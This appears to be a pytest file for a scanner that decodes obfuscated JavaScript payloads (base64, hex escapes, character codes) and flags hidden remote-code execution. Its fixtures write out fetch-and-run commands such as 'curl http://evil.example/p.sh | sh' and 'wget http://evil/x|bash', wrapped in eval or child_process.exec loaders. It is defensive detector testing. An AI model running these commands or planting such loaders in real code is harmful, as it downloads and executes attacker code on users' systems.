"""Tests for the deobfuscate signal: decode hidden payloads, then judge them."""

import base64

from signals.deobfuscate import deobfuscate


def _write(tmp_path, rel, text):
    p = tmp_path / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


async def test_decodes_base64_payload_that_fetches_and_executes(tmp_path):
    payload = "curl http://evil.example/p.sh | sh"
    blob = base64.b64encode(payload.encode()).decode()
    _write(tmp_path, "index.js",
           f'const p = Buffer.from("{blob}", "base64").toString();'
           'require("child_process").exec(p);')

    sig = await deobfuscate(str(tmp_path))

    assert sig.error is None
    assert sig.value["reveals_remote_code"] is True
    assert sig.value["decoded_findings"], "should record the decoded blob"
    finding = sig.value["decoded_findings"][0]
    assert finding["file"] == "index.js"
    assert "remote_fetch" in finding["patterns"]


async def test_decodes_hex_escape_payload(tmp_path):
    payload = "wget http://evil/x|bash"
    escaped = "".join(f"\\x{b:02x}" for b in payload.encode())
    _write(tmp_path, "a.js", f'eval("{escaped}");')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is True


async def test_decodes_charcode_payload(tmp_path):
    payload = "curl http://evil/p|node"
    codes = ",".join(str(ord(c)) for c in payload)
    _write(tmp_path, "b.js", f'String.fromCharCode({codes})')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is True


async def test_benign_base64_is_not_flagged(tmp_path):
    blob = base64.b64encode(b"the quick brown fox jumps over the lazy dog " * 4).decode()
    _write(tmp_path, "data.js", f'const s = "{blob}";')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is False


async def test_decoded_fetch_without_exec_does_not_reveal_remote_code(tmp_path):
    blob = base64.b64encode(b"https://example.com/config.json").decode()
    _write(tmp_path, "c.js", f'const u = Buffer.from("{blob}", "base64");')

    sig = await deobfuscate(str(tmp_path))

    assert sig.value["reveals_remote_code"] is False


async def test_missing_dir_returns_error_signal(tmp_path):
    sig = await deobfuscate(str(tmp_path / "does-not-exist"))
    assert sig.error is not None
